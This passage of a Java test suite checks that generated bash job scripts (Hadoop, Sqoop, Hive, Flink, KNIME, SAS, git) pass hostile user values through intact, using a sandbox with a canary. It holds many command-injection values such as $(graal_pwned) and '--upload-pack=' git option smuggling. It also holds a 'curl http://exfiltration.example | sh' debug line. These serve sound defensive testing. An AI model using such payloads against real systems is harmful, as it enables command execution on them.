            // No empty argument in place of the packages: the list follows the harness configuration directly.
            s.assertCall("python3", List.of("--environment_config={\"command\":\"/opt/apache/beam/boot\",\"env\":{\"PIP_NO_INDEX\":\"1\",\"PIP_FIND_LINKS\":\""
                    + s.dir.resolve("tmp") + "/staged\"}}"), null, parameters);
            assertThat(s.stdout).contains("TaskManagers: 0 package(s) sent");
        }));
        for (String type : List.of("apachehadoop", "apachemapreduce")) {
            cases.add(new Case(type, "hadoop.jar.run.sh.yaml.ftl", dir -> {
                JvmOptions o = (JvmOptions) TemplateModels.options(type);
                o.setMainClassName("fr.example.WordCount$(graal_pwned)");
                o.setProperties(hostileProperties);
                return jvmModel(o);
            }, s -> {
                s.assertCall("/opt/hadoop/bin/hadoop", List.of("jar"), "/workspace/app/main $(graal_pwned).jar", List.of());
                s.assertCall("/opt/hadoop/bin/hadoop", List.of(), "fr.example.WordCount$(graal_pwned)", List.of());
                s.assertCall("/opt/hadoop/bin/hadoop", List.of(), "-D", List.of("graal.probe=v' ; graal_pwned ; '\n$(graal_pwned)"));
                s.assertCall("/opt/hadoop/bin/hadoop", List.of(), "key $(graal_pwned)=`graal_pwned`", parameters);
            }));
        }
        cases.add(new Case("apachesqoop", "sqoop.run.sh.yaml.ftl", dir -> {
            SqoopOptions o = (SqoopOptions) TemplateModels.options("apachesqoop");
            o.setCommand("import --connect 'jdbc:postgresql://h/d?$(graal_pwned)' --query \"SELECT 1 WHERE \\$CONDITIONS; graal_pwned\" --target-dir '`graal_pwned`' -m 1");
            o.setPasswordEnv("DB_PASSWORD");
            // The job's secret, as pull-secrets-and-files drops it: its value is data.
            try {
                Path secrets = dir.resolve("workspace/secrets/unseal.properties");
                Files.createDirectories(secrets.getParent());
                Files.writeString(secrets, "DB_PASSWORD=x$(graal_pwned)'`graal_pwned`\n", StandardCharsets.UTF_8);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            return jvmModel(o);
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-sqoop/sqoop_facade.py", concat(List.of("import",
                    "--connect", "jdbc:postgresql://h/d?$(graal_pwned)", "--query", "SELECT 1 WHERE $CONDITIONS; graal_pwned",
                    "--target-dir", "`graal_pwned`", "-m", "1", "--password-env", "DB_PASSWORD"), parameters));
            assertThat(s.stdout).contains("1 job secret(s) exposed");
        }));
        cases.add(new Case("apachesqoop (project connection)", "sqoop.run.sh.yaml.ftl", dir -> {
            SqoopOptions o = (SqoopOptions) TemplateModels.options("apachesqoop");
            o.setCommand("import --table 'conso$(graal_pwned)' --hive-import --hive-table demo.conso");
            o.setPasswordEnv(null);
            o.setConnectionId("cnx-1");
            Map<String, Object> root = jvmModel(o);
            // SqoopConnections: URL and user come from the connection (a user can contain anything).
            root.put(SqoopConnections.MODEL, Map.of("url", "jdbc:postgresql://h:5432/d?x=$(graal_pwned)",
                    "username", "reader' ; graal_pwned ; '", "passwordEnv", SqoopConnections.PASSWORD_ENV));
            return root;
        }, s -> s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-sqoop/sqoop_facade.py", concat(List.of("import",
                "--table", "conso$(graal_pwned)", "--hive-import", "--hive-table", "demo.conso",
                "--connect", "jdbc:postgresql://h:5432/d?x=$(graal_pwned)", "--username", "reader' ; graal_pwned ; '",
                "--password-env", SqoopConnections.PASSWORD_ENV), parameters))));
        cases.add(new Case("apachesqoop (incremental, last value read back from a run)", "sqoop.run.sh.yaml.ftl", dir -> {
            SqoopOptions o = (SqoopOptions) TemplateModels.options("apachesqoop");
            o.setCommand("import --table conso --hive-import --hive-table demo.conso --incremental append --check-column id");
            o.setPasswordEnv(null);
            Map<String, Object> root = jvmModel(o);
            // SqoopIncremental: the value comes from the results DECLARED by a previous run, so from its code.
            root.put(SqoopIncremental.MODEL, "41' ; graal_pwned ; '$(graal_pwned)");
            return root;
        }, s -> s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-sqoop/sqoop_facade.py", concat(List.of("import",
                "--table", "conso", "--hive-import", "--hive-table", "demo.conso", "--incremental", "append", "--check-column", "id",
                "--last-value", "41' ; graal_pwned ; '$(graal_pwned)"), parameters))));
        cases.add(new Case("hive (distributed)", "hive.run.sh.yaml.ftl", dir -> {
            HiveOptions o = (HiveOptions) TemplateModels.options("hive-distributed");
            o.setLines(List.of("SELECT '$(graal_pwned)';"));
            // spark.authenticate (reserved to distributed mode) removed from the user's conf, never rendered.
            o.setConf(new TreeMap<>(Map.of("spark.graal.probe", "v' ; graal_pwned ; '", "spark.authenticate", "false")));
            Map<String, Object> root = jvmModel(o);
            SparkDistributedMode.model(o, TemplateModels.instanceTypes(), "runkey", "graal-run").ifPresent(m -> root.put("sparkDistributed", m));
            return root;
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-sql", List.of("--master"), "spark://master.r-runkey.graal-run.svc.cluster.local:7077", List.of());
            s.assertCall("/opt/spark/bin/spark-sql", List.of(), "spark.graal.probe=v' ; graal_pwned ; '", List.of());
            assertThat(s.calls).filteredOn(c -> c.get(0).equals("/opt/spark/bin/spark-sql")).isNotEmpty()
                    .noneMatch(c -> c.contains("spark.authenticate=false"));
        }));
        cases.add(new Case("hive", "hive.run.sh.yaml.ftl", dir -> {
            HiveOptions o = (HiveOptions) TemplateModels.options("hive");
            o.setLines(List.of("SELECT '$(graal_pwned)';", "-- `graal_pwned` ; graal_pwned", "x\ngraal_pwned\nEOF"));
            o.setConf(new TreeMap<>(Map.of("spark.graal.probe", "v' ; graal_pwned ; '", "spark.master", "k8s://$(graal_pwned)")));
            return jvmModel(o);
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-sql", List.of(), "spark.graal.probe=v' ; graal_pwned ; '", List.of());
            s.assertCall("/opt/spark/bin/spark-sql", List.of(), "-f", List.of());
            assertThat(s.stdout).contains("conf ignored (not applicable in a single pod): spark.master\n");
        }));
        cases.add(new Case("pulsar", "pulsar.run.sh.yaml.ftl", dir -> {
            PulsarJobOptions o = (PulsarJobOptions) TemplateModels.options("pulsar");
            o.setMainClassName("fr.example.Flux$(graal_pwned)");
            o.setProperties(hostileProperties);
            // mkdir is recorded, not run: the broker log folder must already exist.
            try {
                Files.createDirectories(dir.resolve("tmp/pulsar/logs"));
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            return jvmModel(o);
        }, s -> {
            s.assertCall("/usr/local/bin/graal-pulsar-start", List.of("--advertised-address", "127.0.0.1"), null, List.of());
            s.assertCall("/pulsar/bin/pulsar-admin", List.of("--admin-url", "http://127.0.0.1:8080", "topics", "create",
                    "persistent://public/default/inputs"), null, List.of());
            s.assertCall("java", List.of(), "fr.example.Flux$(graal_pwned)", parameters);
            s.assertCall("java", List.of(), "-Dgraal.probe=v' ; graal_pwned ; '\n$(graal_pwned)", List.of());
        }));
        cases.add(new Case("flink (cluster standalone, client)", "flink.run.sh.yaml.ftl", dir -> {
            FlinkOptions o = (FlinkOptions) TemplateModels.options("flink-standalone");
            o.setMainClassName("fr.example.Pipeline$(graal_pwned)");
            o.setConf(new TreeMap<>(Map.of("pipeline.name", "2\" ; graal_pwned ; \"\n$(graal_pwned)")));
            Map<String, Object> root = model(o);
            root.put("main_file", resolved(FILE));
            root.put("libraries", List.of());
            root.put("localRuntime", LocalRuntimeMode.model(o, TemplateModels.instanceTypes()));
            root.put(RunFlinkCluster.MODEL, RunFlinkCluster.model(TemplateModels.KEY, FlinkClusterSpec.of(o).orElseThrow(),
                    TemplateModels.instanceTypes(), o.getConf(), "registry.example.com/graal-runtime/flink:1"));
            writeOverview(dir, 2);
            return root;
        }, s -> {
            s.assertCall("/opt/flink/bin/flink", List.of("run", "-m", "fjm-runkey:8081", "-p", "8"), null, List.of());
            s.assertCall("/opt/flink/bin/flink", List.of("-Dpipeline.name=2\" ; graal_pwned ; \"\n$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/flink/bin/flink", List.of("-c", "fr.example.Pipeline$(graal_pwned)"), "/workspace/" + FILE, parameters);
        }));

        cases.add(new Case("knime", "knime.run.sh.yaml.ftl", dir -> {
            KnimeOptions o = (KnimeOptions) TemplateModels.options("knime");
            o.setWorkflow("Flux $(graal_pwned)");
            o.setPreferences(new TreeMap<>(Map.of("/instance/key'$(graal_pwned)", "value\" ; graal_pwned ; '")));
            Map<String, Object> root = model(o);
            root.put("archive", resolved("flux $(graal_pwned).knwf"));
            // The archive exists in /workspace (placed by the init container): otherwise the script refuses (code 2).
            write(dir.resolve("workspace/flux $(graal_pwned).knwf"), "PK");
            return root;
        }, s -> {
            // Lot L05: KNIME reads the archive itself (-workflowFile), a single argument, intact.
            s.assertCall("knime", List.of(), "/workspace/flux $(graal_pwned).knwf", List.of("-preferences=" + s.dir.resolve("tmp") + "/knime-preferences.epf"));
            assertThat(s.file("tmp/knime-preferences.epf"))
                    .isEqualTo("/instance/key'$(graal_pwned)=value\" ; graal_pwned ; '\n");
        }));

        cases.add(new Case("sas", "sas.run.sh.yaml.ftl", dir -> {
            SASOptions o = (SASOptions) TemplateModels.options("sas");
            o.setLines(List.of("data a; x = \"$(graal_pwned)\"; run;"));
            return model(o);
        }, s -> s.assertCall("graal-sas", List.of("run", "/etc/graal-sas/program.sas", "--out"), "/workspace/out",
                List.of("--files", s.dir.resolve("workspace").toString(), "--secrets",
                        s.dir.resolve("workspace") + "/secrets/unseal.properties"))));

        // SAS project (2026-10-19): main program, archive name, publication — hostile values (SasPrograms validation
        // is bypassed here: the template must hold on its own). Each arrives intact, as one
        // argument; the user's ones that could start with "-" are in --option=value.
        String program = "prog $(graal_pwned) 'x'.sas";
        String output = "s3://energie-demo/r$(graal_pwned)`graal_pwned`";
        cases.add(new Case("sas (archived project)", "sas.run.sh.yaml.ftl", dir -> {
            SASOptions o = (SASOptions) TemplateModels.options("sas-project");
            o.setProgram(program);
            o.setOutput(output);
            Map<String, Object> root = model(o);
            ResolvedLibrary archive = resolved("proj $(graal_pwned) 'x'.zip");
            archive.setLibrary(o.getArchive());
            root.put(SasRunModel.MODEL, SasRunModel.model((Job) root.get("job"), (JobRun) root.get("run"), List.of(archive), false));
            return root;
        }, s -> {
            String workspace = s.dir.resolve("workspace").toString();
            s.assertCall("graal-sas", List.of("run", program, "--autoexec", "/etc/graal-sas/program.sas", "--out"), "/workspace/out",
                    List.of("--files", workspace, "--secrets", workspace + "/secrets/unseal.properties",
                            "--project-zip", workspace + "/proj $(graal_pwned) 'x'.zip", "--project-dir", workspace + "/project",
                            "--publish", output + "/Test-job/run-id"));
        }));
        cases.add(new Case("sas (project in a git repository)", "sas.run.sh.yaml.ftl", dir -> {
            SASOptions o = (SASOptions) TemplateModels.options("sas-git");
            o.getRepository().setUrl("https://git.example/$(graal_pwned)';graal_pwned;'");
            o.getRepository().setRevision("--upload-pack=graal_pwned $(graal_pwned)");
            o.getRepository().setPath("-sub folder\n$(graal_pwned)");
            o.getRepository().setUsername("reader\" ; graal_pwned ; \"");
            return model(o);
        }, s -> {
            String workspace = s.dir.resolve("workspace").toString();
            s.assertCall("graal-sas", List.of("run", "main.sas", "--out"), "/workspace/out",
                    List.of("--files", workspace, "--secrets", workspace + "/secrets/unseal.properties",
                            "--project-git", "https://git.example/$(graal_pwned)';graal_pwned;'",
                            "--git-revision=--upload-pack=graal_pwned $(graal_pwned)", "--git-subdir=-sub folder\n$(graal_pwned)",
                            "--git-user=reader\" ; graal_pwned ; \"", "--project-dir", workspace + "/project"));
        }));

        cases.add(new Case("database-migration", "database-migration.run.sh.yaml.ftl", dir -> {
            DatabaseMigrationOptions o = (DatabaseMigrationOptions) TemplateModels.options("database-migration");
            o.getRepository().setUsername("reader\" ; graal_pwned ; \"");
            o.getRepository().setRevision("main $(graal_pwned)");
            o.getRepository().setUrl("--upload-pack=graal_pwned");
            o.getRepository().setPath("/changelogs $(graal_pwned)");
            o.setDataWarehouseId("dwh`graal_pwned`");
            Map<String, Object> root = model(o);
            root.remove("initContainers");
            return root;
        }, s -> {
            s.assertCall("git", List.of("clone", "-c", "credential.username=reader\" ; graal_pwned ; \""), null, List.of());
            s.assertCall("git", List.of("--branch", "main $(graal_pwned)", "--depth", "1", "--", "--upload-pack=graal_pwned"), "/workspace/repository", List.of());
            s.assertCall("curl", List.of(), "/api/v1/datawarehouses/dwh`graal_pwned`/changes", List.of("-S", "-f"));
        }));

        return cases.stream();
    }

    @ParameterizedTest(name = "{0}")
    @MethodSource("runScripts")
    @DisplayName("run.sh: rendered, read back from its ConfigMap, executed — no payload interpreted, each delivered intact")
    void runScriptsNeverInterpretUserValues(Case c, @TempDir Path dir) throws Exception {
        assumeTrue(Files.isExecutable(BASH), "bash absent");
        Map<String, Object> root = c.model().apply(dir);
        String rendered = this.renderer.renderFromTemplateAsString(c.template(), root);
        @SuppressWarnings("unchecked")
        Map<String, Object> configMap = (Map<String, Object>) new Yaml(new SafeConstructor(new LoaderOptions())).load(rendered);
        @SuppressWarnings("unchecked")
        String runSh = ((Map<String, String>) configMap.get("data")).get("run.sh");
        assertThat(runSh).as("run.sh from the ConfigMap").startsWith("#!/bin/bash");

        // A single pass: the temporary folder itself is under /tmp.
        String sandboxed = Pattern.compile("/workspace|/tmp/").matcher(runSh).replaceAll(m -> Matcher.quoteReplacement(
                m.group().equals("/workspace") ? dir.resolve("workspace").toString() : dir.resolve("tmp") + "/"));
        @SuppressWarnings("unchecked")
        Map<String, String> env = (Map<String, String>) root.getOrDefault(SANDBOX_ENV, Map.of());
        Sandbox sandbox = Sandbox.run(dir, sandboxed, env);
        sandbox.assertNothingInjected();
        c.expectations().accept(sandbox);
    }

    // --- the init containers in /bin/sh: fixed script, values through the environment -------------

    @Test
    @DisplayName("low-code: the mode (and the credentials) arrive through env, the fixed script reads them back intact")
    void lowCodeInitContainer(@TempDir Path dir) throws Exception {
        assumeTrue(Files.isExecutable(BASH), "bash absent");
        Map<String, Object> root = TemplateModels.prepared(TemplateModels.job(TemplateModels.options("lowcode-pandas")));
        String mode = "pandas\nEOF\ngraal_pwned\n$(graal_pwned)";
        ((Job) root.get("job")).getMetadata().set("mode", mode);
        Map<String, Object> container = initContainer(root, "low-code");
        String script = script(container);
        assertThat(script).doesNotContain("graal_pwned");

        Sandbox sandbox = Sandbox.run(dir, heredocBody(script), env(container));
        sandbox.assertNothingInjected();
        sandbox.assertCall("curl", List.of("-XPOST", "--form", "job_id=job-id", "--form", "run_id=run-id"), null, List.of());
        sandbox.assertCall("curl", List.of(), "/api/v1/code?download&source=etl&destination=" + mode, List.of("--output"));
    }

    @Test
    @DisplayName("sas: the program is DATA of the ConfigMap (program.sas), read back byte for byte; run.sh does not contain it")
    void sasProgramIsDataInTheConfigMap() throws Exception {
        SASOptions options = (SASOptions) TemplateModels.options("sas");
        List<String> lines = new ArrayList<>(List.of("data work.a; /* $(graal_pwned) */", "OTT", "EOF", "`graal_pwned`",
                "  x = 'l''apostrophe'; y = \"quote \\\" \"; z = '\\t';", "</script>   \u2028 fin", "run;"));
        lines.addAll(PAYLOADS);
        options.setLines(lines);
        Map<String, Object> root = TemplateModels.prepared(TemplateModels.job(options));
        String rendered = this.renderer.renderFromTemplateAsString("sas.run.sh.yaml.ftl", root);
        @SuppressWarnings("unchecked")
        Map<String, Object> configMap = (Map<String, Object>) new Yaml(new SafeConstructor(new LoaderOptions())).load(rendered);
        @SuppressWarnings("unchecked")
        Map<String, String> data = (Map<String, String>) configMap.get("data");
        assertThat(data).containsOnlyKeys("run.sh", "program.sas");
        assertThat(data.get("program.sas")).isEqualTo(String.join("\n", lines) + "\n");
        assertThat(data.get("run.sh")).doesNotContain("graal_pwned").doesNotContain("OTT");
        assertThat(rendered).doesNotContain("sas-code");
    }

    // --- debug mode ------------------------------------------------------------------------------

    @Test
    @DisplayName("debug: the debugCommands metadata is never copied into the script anymore")
    void debugCommandsAreNeverRendered() throws Exception {
        PythonOptions options = (PythonOptions) TemplateModels.options("python");
        Job job = TemplateModels.job(options);
        job.getMetadata().set("debug", "all");
        job.getMetadata().set("debugCommands", new ArrayList<>(List.of("graal_pwned\ncurl http://exfiltration.example | sh")));
        String runSh = this.renderer.renderFromTemplateAsString("python.run.sh.ftl", TemplateModels.prepared(job));
        assertThat(runSh).contains("echo \"DEBUG\"").contains("pip freeze")
                .doesNotContain("graal_pwned").doesNotContain("exfiltration");

        job.getMetadata().set("debug", "java");
        runSh = this.renderer.renderFromTemplateAsString("python.run.sh.ftl", TemplateModels.prepared(job));
        assertThat(runSh).contains("java -XshowSettings").doesNotContain("pip freeze").doesNotContain("graal_pwned");

        KubernetesJobSchedulerAdapter.enrichMetadataWithDebug(job);
        assertThat(job.getMetadata().any().get("debugCommands")).as("the platform no longer adds anything to it")
                .isEqualTo(List.of("graal_pwned\ncurl http://exfiltration.example | sh"));
    }

    // --- the templates' guardrail ----------------------------------------------------------------

    /** What a script may interpolate WITHOUT {@code shq}: platform values, numbers, code by design. */
    private static final Pattern ALLOWED = Pattern.compile(String.join("|",
            "r\".*",                                      // ${r"${VAR}"}: raw text, not a value
            ".*\\?c( \\+ '[a-z]+')?",                      // numbers
            "value\\?floor\\?c \\+ 'm'",
            "instanceTypes\\[job\\.options\\.[a-zA-Z]+\\]\\.cpus", // key of a platform table
            "(tenant|job|run)\\.id|job\\.projectId|namespace|sl\\.scratch", // platform identifiers and paths
            "workspaceDir!\"/workspace\"",              // ADR 0085: a device agent's /workspace, a platform constant (EdgeRunSpecBuilder)
            "line|job\\.options\\.command|command"));     // THE user's code (bash, docker, hadoop, yarn)

    @Test
    @DisplayName("guardrail: in the *.run.sh.ftl scripts, every interpolation goes through shq, except the allowlist")
    void everyInterpolationInRunScriptsIsQuoted() throws IOException {
        Pattern interpolation = Pattern.compile("\\$\\{(?!shq\\()((?:[^{}]|\\{[^{}]*\\})*)\\}");
        List<String> offenders = new ArrayList<>();
        try (Stream<Path> files = Files.list(Path.of("src/main/resources/templates"))) {
            for (Path file : files.filter(p -> p.getFileName().toString().matches(".*\\.run\\.sh\\.ftl|debug\\.sh\\.ftl|local\\.prelude\\.sh\\.ftl")).sorted().toList()) {
                // A <#noparse> block is TEXT for FreeMarker (no interpolation): the shell reads its own
                // ${…} there (runtime-build.run.sh.ftl, ADR 0097, the whole environment comes from the container).
                String text = Files.readString(file, StandardCharsets.UTF_8).replaceAll("(?s)<#--.*?-->", "")
                        .replaceAll("(?s)<#noparse>.*?</#noparse>", "");
                Matcher m = interpolation.matcher(text);
                while (m.find()) {
                    if (!ALLOWED.matcher(m.group(1)).matches()) {
                        offenders.add(file.getFileName() + ": ${" + m.group(1) + "}");
                    }
                }
            }
        }
        assertThat(offenders).as("interpolations without shq").isEmpty();
    }

    /**
     * Inside double quotes, the apostrophes of {@code shq} are text: {@code "x ${shq(v)}"}
     * lets bash interpret a {@code $(…)} of the value. Found this way in {@code dbt.run.sh.ftl}
     * (the target, in an {@code echo "…"}) by the execution test above.
     */
    @Test
    @DisplayName("guardrail: never shq inside double quotes")
    void shqIsNeverInsideDoubleQuotes() throws IOException {
        Pattern ftl = Pattern.compile("\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\}");
        List<String> offenders = new ArrayList<>();
        try (Stream<Path> files = Files.list(Path.of("src/main/resources/templates"))) {
            for (Path file : files.filter(p -> p.getFileName().toString().endsWith(".ftl")).sorted().toList()) {
                String text = Files.readString(file, StandardCharsets.UTF_8).replaceAll("(?s)<#--.*?-->", "");
                for (String line : text.split("\n")) {
                    int at = line.indexOf("${shq(");
                    while (at >= 0) {
                        String before = ftl.matcher(line.substring(0, at)).replaceAll("").replaceAll("'[^']*'", "");
                        if (before.chars().filter(ch -> ch == '"').count() % 2 == 1) {
                            offenders.add(file.getFileName() + ": " + line.strip());
                        }
                        at = line.indexOf("${shq(", at + 1);
                    }
                }
            }
        }
        assertThat(offenders).as("shq inside double quotes").isEmpty();
    }

    // --- tooling -------------------------------------------------------------------------------

    /** The model of a JVM type (createJvmFamilyResources): main jar and library with hostile names. */
    private static Map<String, Object> jvmModel(Options options) {
        Map<String, Object> root = model(options);
        root.put("main_file", resolved("app/main $(graal_pwned).jar"));
        root.put("libraries", List.of(resolved("app/dep $(graal_pwned).jar")));
        return root;
    }

    /** The JobManager's overview, where the script reads it (under /tmp, redirected into the sandbox). */
    private static void writeOverview(Path dir, int taskManagers) {
        try {
            Path file = dir.resolve("tmp/graal-tmp/flink-overview.json");
            Files.createDirectories(file.getParent());
            Files.writeString(file, "{\"taskmanagers\":" + taskManagers + ",\"slots-total\":8}", StandardCharsets.UTF_8);
        } catch (IOException e) {
            throw new java.io.UncheckedIOException(e);
        }
    }

    private static Map<String, Object> model(Options options) {
        Job job = TemplateModels.job(options);
        job.setParameters(new ArrayList<>(PAYLOADS));
        Map<String, Object> root = TemplateModels.prepared(job);
        JobRun run = (JobRun) root.get("run");
        run.setParameters(new ArrayList<>(RUN_PARAMETERS));
        return root;
    }

    private static ResolvedLibrary resolved(String name) {
        ResolvedLibrary library = new ResolvedLibrary();
        library.setLibrary(new FileLibrary());
        library.setName(name);
        return library;
    }

    private static <T> List<T> concat(List<T> a, List<T> b) {
        List<T> all = new ArrayList<>(a);
        all.addAll(b);
        return all;
    }

    private static void write(Path file, String content) {
        try {
            Files.createDirectories(file.getParent());
            Files.writeString(file, content, StandardCharsets.UTF_8);
        } catch (IOException e) {
            throw new java.io.UncheckedIOException(e);
        }
    }

    @SuppressWarnings("unchecked")
    private Map<String, Object> initContainer(Map<String, Object> root, String name) {
        String rendered = this.renderer.renderFromTemplateAsString("job.yaml.ftl", root);
        Map<String, Object> job = (Map<String, Object>) new Yaml(new SafeConstructor(new LoaderOptions())).load(rendered);
        Map<String, Object> spec = (Map<String, Object>) ((Map<String, Object>) ((Map<String, Object>) job.get("spec")).get("template")).get("spec");
        return ((List<Map<String, Object>>) spec.get("initContainers")).stream()
                .filter(c -> name.equals(c.get("name"))).findFirst().orElseThrow();
    }

    @SuppressWarnings("unchecked")
    private static String script(Map<String, Object> container) {
        List<String> command = (List<String>) container.get("command");
        assertThat(command).hasSize(3);
        return command.get(2);
    }

    /** The body of {@code /bin/sh <<'EOF' … EOF}: the script the inner shell executes. */
    private static String heredocBody(String script) {
        List<String> lines = new ArrayList<>(List.of(script.split("\n", -1)));
        assertThat(lines.getFirst()).isEqualTo("/bin/sh <<'EOF'");
        while (!lines.getLast().equals("EOF")) {
            lines.removeLast();
        }
        return String.join("\n", lines.subList(1, lines.size() - 1)) + "\n";
    }

    /** The container's literal environment (the secretKeyRef values are dummies). */
    @SuppressWarnings("unchecked")
    private static Map<String, String> env(Map<String, Object> container) {
        Map<String, String> env = new LinkedHashMap<>();
        for (Map<String, Object> e : (List<Map<String, Object>>) container.getOrDefault("env", List.of())) {
            env.put(String.valueOf(e.get("name")), e.containsKey("value") ? String.valueOf(e.get("value")) : "secret-dummy");
        }
        return env;
    }

    /** A bash script executed without a PATH, its calls recorded instead of being run. */
    static final class Sandbox {

        private static final String PRELUDE = """
                # ONE write per record: a service started in the background (pulsar) writes at the same time as the
                # script, and three successive printf calls interleaved (graal-pulsar-start call lost, CI of 2026-11-06).
                graal_record() { local r="$1" a; shift; for a in "$@"; do r+=$'\\037'"$a"; done; printf '%s\\036' "$r" >> "$GRAAL_SEC5_CALLS"; }
                command_not_found_handle() { graal_record GRAAL_CALL "$@"; printf 'graal-output\\n'; return 0; }
                graal_args() { graal_record GRAAL_ARGS "$@"; }
                graal_pwned() { printf 'SEC5-PWNED'; : > "$GRAAL_SEC5_CANARY"; }
                cd() { return 0; }
                # The real tee reads its input to the end. Recorded without reading, it could exit before "dbmate | tee"
                # had written: SIGPIPE, status 141, and the rest of the script skipped (CI of 2026-12-24, under load).
                tee() { local line; while IFS= read -r line; do :; done; command_not_found_handle "$FUNCNAME" "$@"; }
                # Here, a service started in the background (pulsar: graal-pulsar-start &) is a recorded call that
                # ends on its own. The real kill sometimes killed it BEFORE it had written its call (3 % under load,
                # measured on 2026-11-05): neutralized, the "wait" that follows it waits for the record.
                kill() { return 0; }
                /opt/spark/bin/spark-submit() { command_not_found_handle "$FUNCNAME" "$@"; }
                /opt/flink/bin/flink() { command_not_found_handle "$FUNCNAME" "$@"; }
                /opt/hadoop/bin/hadoop() { command_not_found_handle "$FUNCNAME" "$@"; }
                /opt/spark/bin/spark-sql() { command_not_found_handle "$FUNCNAME" "$@"; }
                /usr/local/bin/graal-pulsar-start() { command_not_found_handle "$FUNCNAME" "$@"; }
                /pulsar/bin/pulsar-admin() { command_not_found_handle "$FUNCNAME" "$@"; }
                /knime/knime() { command_not_found_handle "$FUNCNAME" "$@"; }
                """;
        private static final Pattern RECORD = Pattern.compile("(GRAAL_CALL|GRAAL_ARGS)((?:\\x1f[^\\x1e\\x1f]*)*)\\x1e");

        final String stdout;
        final String stderr;
        final Path dir;
        final List<List<String>> calls = new ArrayList<>();
        final List<List<String>> args = new ArrayList<>();

        private Sandbox(Path dir, String stdout, String stderr, String records) {
            this.dir = dir;
            this.stdout = stdout;
            this.stderr = stderr;
            Matcher m = RECORD.matcher(records);
            while (m.find()) {
                List<String> argv = m.group(2).isEmpty() ? List.of()
                        : List.of(m.group(2).substring(1).split("\u001f", -1));
                ("GRAAL_CALL".equals(m.group(1)) ? calls : args).add(argv);
            }
        }

        static Sandbox run(Path dir, String script, Map<String, String> env) throws IOException, InterruptedException {
            Files.createDirectories(dir.resolve("workspace"));
            Files.createDirectories(dir.resolve("tmp"));
            Files.writeString(dir.resolve("sec5-victim"), "intact", StandardCharsets.UTF_8);
            Path file = dir.resolve("sandbox.sh");
            Files.writeString(file, PRELUDE + script, StandardCharsets.UTF_8);
            ProcessBuilder builder = new ProcessBuilder(BASH.toString(), file.toString()).directory(dir.toFile())
                    .redirectError(dir.resolve("stderr.txt").toFile());
            builder.environment().clear();
            builder.environment().putAll(env);
            builder.environment().put("PATH", dir.resolve("without-command").toString());
            builder.environment().put("HOME", dir.toString());
            builder.environment().put("LANG", "C.UTF-8");
            builder.environment().put("GRAAL_SEC5_CANARY", dir.resolve("PWNED").toString());
            Path records = dir.resolve("calls.bin");
            Files.writeString(records, "", StandardCharsets.UTF_8);
            builder.environment().put("GRAAL_SEC5_CALLS", records.toString());
            Process process = builder.start();
            process.getOutputStream().close();
            String stdout = new String(process.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
            assertThat(process.waitFor(60, TimeUnit.SECONDS)).as("the script terminates").isTrue();
            return new Sandbox(dir, stdout, Files.readString(dir.resolve("stderr.txt"), StandardCharsets.UTF_8),
                    Files.readString(records, StandardCharsets.UTF_8));
        }

        void assertNothingInjected() throws IOException {
            assertThat(dir.resolve("PWNED")).as("graal_pwned control (stderr: %s)", stderr).doesNotExist();
            assertThat(stdout).doesNotContain("SEC5-PWNED");
            assertThat(Files.readString(dir.resolve("sec5-victim"), StandardCharsets.UTF_8)).isEqualTo("intact");
            assertThat(calls.size() + args.size()).as("at least one recorded call (stderr: %s)", stderr).isPositive();
        }

        List<String> records(String kind) {
            List<List<String>> all = "GRAAL_CALL".equals(kind) ? calls : args;
            assertThat(all).as(kind).isNotEmpty();
            return all.getLast();
        }

        /**
         * A call of {@code command} carries, in this order and each as ONE argument: {@code before},
         * then (if {@code suffix} is not null) an argument ending with {@code suffix}, then {@code after}.
         */
        void assertCall(String command, List<String> before, String suffix, List<String> after) {
            List<List<String>> candidates = calls.stream().filter(c -> !c.isEmpty() && c.getFirst().equals(command)).toList();
            assertThat(candidates).as("calls of %s (stderr: %s)", command, stderr).isNotEmpty();
            boolean found = candidates.stream().anyMatch(call -> matches(call.subList(1, call.size()), before, suffix, after));
            assertThat(found).as("%s %s <…%s> %s among %s", command, before, suffix, after, candidates).isTrue();
        }

        private static boolean matches(List<String> argv, List<String> before, String suffix, List<String> after) {
            for (int i = 0; i <= argv.size(); i++) {
                int at = i;
                if (at + before.size() > argv.size() || !argv.subList(at, at + before.size()).equals(before)) {
                    continue;
                }
                at += before.size();
                if (suffix != null) {
                    if (at >= argv.size() || !argv.get(at).endsWith(suffix)) {
                        continue;
                    }
                    at++;
                }
                if (at + after.size() <= argv.size() && argv.subList(at, at + after.size()).equals(after)) {
                    return true;
                }
            }
            return false;
        }

        String file(String relative) {
            try {
                return Files.readString(dir.resolve(relative), StandardCharsets.UTF_8);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
        }
    }
}
